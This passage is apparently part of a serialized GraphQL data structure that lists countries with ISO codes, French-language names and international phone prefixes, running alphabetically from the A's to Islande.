                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVH_",
                                code: "AQ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Antarctique",
                                },
                                phoneCodePrefix: "672",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUf_",
                                code: "AG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Antigua-et-Barbuda",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0H_",
                                code: "SA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Arabie\x20saoudite",
                                },
                                phoneCodePrefix: "966",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVL_",
                                code: "AR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Argentine",
                                },
                                phoneCodePrefix: "54",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQU3_",
                                code: "AM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Arm\u00E9nie",
                                },
                                phoneCodePrefix: "374",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVf_",
                                code: "AW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Aruba",
                                },
                                phoneCodePrefix: "297",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVX_",
                                code: "AU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Australie",
                                },
                                phoneCodePrefix: "61",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVT_",
                                code: "AT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Autriche",
                                },
                                phoneCodePrefix: "43",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVr_",
                                code: "AZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Azerba\u00EFdjan",
                                },
                                phoneCodePrefix: "994",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlP_",
                                code: "BS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bahamas",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkj_",
                                code: "BH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bahre\u00EFn",
                                },
                                phoneCodePrefix: "973",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkT_",
                                code: "BD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bangladesh",
                                },
                                phoneCodePrefix: "880",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkL_",
                                code: "BB",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Barbade",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkX_",
                                code: "BE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Belgique",
                                },
                                phoneCodePrefix: "32",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlr_",
                                code: "BZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Belize",
                                },
                                phoneCodePrefix: "501",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkr_",
                                code: "BJ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "B\u00E9nin",
                                },
                                phoneCodePrefix: "229",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQk3_",
                                code: "BM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bermudes",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlT_",
                                code: "BT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bhoutan",
                                },
                                phoneCodePrefix: "975",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQln_",
                                code: "BY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bi\u00E9lorussie",
                                },
                                phoneCodePrefix: "375",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQk__",
                                code: "BO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bolivie",
                                },
                                phoneCodePrefix: "591",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkH_",
                                code: "BA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bosnie-Herz\u00E9govine",
                                },
                                phoneCodePrefix: "387",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlf_",
                                code: "BW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Botswana",
                                },
                                phoneCodePrefix: "267",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlL_",
                                code: "BR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Br\u00E9sil",
                                },
                                phoneCodePrefix: "55",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQk7_",
                                code: "BN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Brunei",
                                },
                                phoneCodePrefix: "673",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkf_",
                                code: "BG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Bulgarie",
                                },
                                phoneCodePrefix: "359",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkb_",
                                code: "BF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Burkina\x20Faso",
                                },
                                phoneCodePrefix: "226",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkn_",
                                code: "BI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Burundi",
                                },
                                phoneCodePrefix: "257",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS0j_",
                                code: "KH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cambodge",
                                },
                                phoneCodePrefix: "855",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ03_",
                                code: "CM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cameroun",
                                },
                                phoneCodePrefix: "237",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0H_",
                                code: "CA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Canada",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1b_",
                                code: "CV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cap-Vert",
                                },
                                phoneCodePrefix: "238",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0z_",
                                code: "CL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Chili",
                                },
                                phoneCodePrefix: "56",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ07_",
                                code: "CN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Chine",
                                },
                                phoneCodePrefix: "86",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1n_",
                                code: "CY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Chypre",
                                },
                                phoneCodePrefix: "357",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0__",
                                code: "CO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Colombie",
                                },
                                phoneCodePrefix: "57",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS03_",
                                code: "KM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Comores",
                                },
                                phoneCodePrefix: "269",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0f_",
                                code: "CG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Congo-Brazzaville",
                                },
                                phoneCodePrefix: "242",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0T_",
                                code: "CD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Congo-Kinshasa",
                                },
                                phoneCodePrefix: "243",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS1D_",
                                code: "KP",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cor\u00E9e\x20du\x20Nord",
                                },
                                phoneCodePrefix: "850",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS1L_",
                                code: "KR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cor\u00E9e\x20du\x20Sud",
                                },
                                phoneCodePrefix: "82",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1L_",
                                code: "CR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Costa\x20Rica",
                                },
                                phoneCodePrefix: "506",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0n_",
                                code: "CI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "C\u00F4te\x20d\u2019Ivoire",
                                },
                                phoneCodePrefix: "225",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSFL_",
                                code: "HR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Croatie",
                                },
                                phoneCodePrefix: "385",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1X_",
                                code: "CU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cuba",
                                },
                                phoneCodePrefix: "53",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQU7_",
                                code: "AN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cura\u00E7ao",
                                },
                                phoneCodePrefix: "599",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1f_",
                                code: "CW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Cura\u00E7ao",
                                },
                                phoneCodePrefix: "599",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViREv_",
                                code: "DK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Danemark",
                                },
                                phoneCodePrefix: "45",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViREr_",
                                code: "DJ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Djibouti",
                                },
                                phoneCodePrefix: "253",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRE3_",
                                code: "DM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Dominique",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRUf_",
                                code: "EG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9gypte",
                                },
                                phoneCodePrefix: "20",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUX_",
                                code: "AE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9mirats\x20arabes\x20unis",
                                },
                                phoneCodePrefix: "971",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRUP_",
                                code: "EC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9quateur",
                                },
                                phoneCodePrefix: "593",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRVL_",
                                code: "ER",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9rythr\u00E9e",
                                },
                                phoneCodePrefix: "291",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRVP_",
                                code: "ES",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Espagne",
                                },
                                phoneCodePrefix: "34",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRUX_",
                                code: "EE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Estonie",
                                },
                                phoneCodePrefix: "372",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1r_",
                                code: "SZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Eswatini",
                                },
                                phoneCodePrefix: "268",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVkH_",
                                code: "VA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "\u00C9tat\x20de\x20la\x20Cit\u00E9\x20du\x20Vatican",
                                },
                                phoneCodePrefix: "379",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVVP_",
                                code: "US",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9tats-Unis",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRVT_",
                                code: "ET",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00C9thiopie",
                                },
                                phoneCodePrefix: "251",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRkr_",
                                code: "FJ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Fidji",
                                },
                                phoneCodePrefix: "679",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRkn_",
                                code: "FI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Finlande",
                                },
                                phoneCodePrefix: "358",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRlL_",
                                code: "FR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "France",
                                },
                                phoneCodePrefix: "33",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0H_",
                                code: "GA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Gabon",
                                },
                                phoneCodePrefix: "241",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR03_",
                                code: "GM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Gambie",
                                },
                                phoneCodePrefix: "220",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0X_",
                                code: "GE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "G\u00E9orgie",
                                },
                                phoneCodePrefix: "995",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1P_",
                                code: "GS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "G\u00E9orgie\x20du\x20Sud-et-les\x20\u00CEles\x20Sandwich\x20du\x20Sud",
                                },
                                phoneCodePrefix: "500",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0j_",
                                code: "GH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ghana",
                                },
                                phoneCodePrefix: "233",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0n_",
                                code: "GI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Gibraltar",
                                },
                                phoneCodePrefix: "350",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1L_",
                                code: "GR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Gr\u00E8ce",
                                },
                                phoneCodePrefix: "30",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0T_",
                                code: "GD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Grenade",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0z_",
                                code: "GL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Groenland",
                                },
                                phoneCodePrefix: "299",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1D_",
                                code: "GP",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guadeloupe",
                                },
                                phoneCodePrefix: "590",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1X_",
                                code: "GU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guam",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1T_",
                                code: "GT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guatemala",
                                },
                                phoneCodePrefix: "502",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0f_",
                                code: "GG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guernesey",
                                },
                                phoneCodePrefix: "44",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR07_",
                                code: "GN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guin\u00E9e",
                                },
                                phoneCodePrefix: "224",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1f_",
                                code: "GW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guin\u00E9e-Bissau",
                                },
                                phoneCodePrefix: "245",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1H_",
                                code: "GQ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guin\u00E9e\x20\u00E9quatoriale",
                                },
                                phoneCodePrefix: "240",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR1n_",
                                code: "GY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guyana",
                                },
                                phoneCodePrefix: "592",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0b_",
                                code: "GF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Guyane\x20fran\u00E7aise",
                                },
                                phoneCodePrefix: "594",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSFT_",
                                code: "HT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ha\u00EFti",
                                },
                                phoneCodePrefix: "509",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSE7_",
                                code: "HN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Honduras",
                                },
                                phoneCodePrefix: "504",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSFX_",
                                code: "HU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Hongrie",
                                },
                                phoneCodePrefix: "36",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlb_",
                                code: "BV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEle\x20Bouvet",
                                },
                                phoneCodePrefix: "47",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ1j_",
                                code: "CX",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEle\x20Christmas",
                                },
                                phoneCodePrefix: "61",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSU3_",
                                code: "IM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEle\x20de\x20Man",
                                },
                                phoneCodePrefix: "44",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkb_",
                                code: "NF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEle\x20Norfolk",
                                },
                                phoneCodePrefix: "672",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVj_",
                                code: "AX",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20\u00C5land",
                                },
                                phoneCodePrefix: "358",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS1n_",
                                code: "KY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Ca\u00EFmans",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0P_",
                                code: "CC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Cocos",
                                },
                                phoneCodePrefix: "61",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0v_",
                                code: "CK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Cook",
                                },
                                phoneCodePrefix: "682",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRk__",
                                code: "FO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20F\u00E9ro\u00E9",
                                },
                                phoneCodePrefix: "298",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSE3_",
                                code: "HM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Heard-et-MacDonald",
                                },
                                phoneCodePrefix: "672",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRkv_",
                                code: "FK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Malouines",
                                },
                                phoneCodePrefix: "500",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVD_",
                                code: "MP",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Mariannes\x20du\x20Nord",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUj_",
                                code: "MH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Marshall",
                                },
                                phoneCodePrefix: "692",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUE7_",
                                code: "PN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Pitcairn",
                                },
                                phoneCodePrefix: "64",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0L_",
                                code: "SB",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Salomon",
                                },
                                phoneCodePrefix: "677",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVEP_",
                                code: "TC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Turques-et-Ca\u00EFques",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVkf_",
                                code: "VG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "\u00CEles\x20Vierges\x20britanniques",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVkn_",
                                code: "VI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "\u00CEles\x20Vierges\x20des\x20\u00C9tats-Unis",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSU7_",
                                code: "IN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Inde",
                                },
                                phoneCodePrefix: "91",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSUT_",
                                code: "ID",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Indon\u00E9sie",
                                },
                                phoneCodePrefix: "62",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSVH_",
                                code: "IQ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Irak",
                                },
                                phoneCodePrefix: "964",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSVL_",
                                code: "IR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Iran",
                                },
                                phoneCodePrefix: "98",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSUX_",
                                code: "IE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Irlande",
                                },
                                phoneCodePrefix: "353",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSVP_",
                                code: "IS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Islande",
                                },
                                phoneCodePrefix: "354",
                              },
                              {
                                __typename: "ConsumerCountry",
